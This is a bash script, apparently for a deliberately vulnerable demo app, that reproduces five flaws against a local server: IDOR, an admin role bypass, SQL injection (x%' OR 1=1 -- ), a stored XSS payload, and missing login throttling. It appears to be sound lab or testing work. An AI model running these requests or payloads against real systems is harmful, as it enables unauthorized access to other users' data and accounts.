#!/usr/bin/env bash
set -euo pipefail

# Run only against this project's local server and fictitious demo accounts.
base='http://127.0.0.1:8080'

login() {
  local username="$1" password="$2"
  jq -nc --arg username "$username" --arg password "$password" \
    '{username:$username,password:$password}' |
    curl --max-time 10 -fsS -H 'Content-Type: application/json' -d @- \
      "$base/api/auth/login" | jq -r '.token'
}

alice_token="$(login alice alice123)"
bob_token="$(login bob bob123)"
admin_token="$(login admin admin123)"

curl --max-time 10 -fsS "$base/v3/api-docs" |
  jq -e '.paths["/api/resources"] != null' >/dev/null
printf 'OpenAPI: OK\n'

bob_id="$(curl --max-time 10 -fsS -H "Authorization: Bearer $bob_token" \
  "$base/api/resources" | jq -r '.[0].id')"
curl --max-time 10 -fsS -H "Authorization: Bearer $alice_token" \
  "$base/api/resources/$bob_id" |
  jq -e '.ownerName == "bob"' >/dev/null
printf 'V01 IDOR: reproduced\n'

curl --max-time 10 -fsS -H "Authorization: Bearer $alice_token" \
  "$base/api/admin/users" |
  jq -e 'any(.[]; .role == "ADMIN")' >/dev/null
printf 'V02 admin role bypass: reproduced\n'

curl --max-time 10 -fsS -G -H "Authorization: Bearer $alice_token" \
  --data-urlencode "q=x%' OR 1=1 -- " "$base/api/resources/search" |
  jq -e 'any(.[]; .ownerName == "bob")' >/dev/null
printf 'V03 SQL injection: reproduced\n'

payload='<img src=x onerror=alert(1)>'
resource_id="$(jq -nc --arg title "$payload" --arg content 'demo content' \
  '{title:$title,content:$content}' |
  curl --max-time 10 -fsS -X POST -H "Authorization: Bearer $alice_token" \
    -H 'Content-Type: application/json' -d @- "$base/api/resources" | jq -r '.id')"
curl --max-time 10 -fsS -H "Authorization: Bearer $admin_token" \
  "$base/api/resources/$resource_id/preview" |
  rg -Fq "$payload"
printf 'V04 unescaped stored HTML: reproduced (resource %s)\n' "$resource_id"

for attempt in {1..12}; do
  code="$(curl --max-time 10 -sS -o /dev/null -w '%{http_code}' \
    -H 'Content-Type: application/json' \
    -d '{"username":"alice","password":"wrongpassword"}' \
    "$base/api/auth/login")"
  if [[ "$code" != '401' ]]; then
    printf 'V05: expected 401 on attempt %s, got %s\n' "$attempt" "$code" >&2
    exit 1
  fi
done
printf 'V05 no login throttling: reproduced\n'
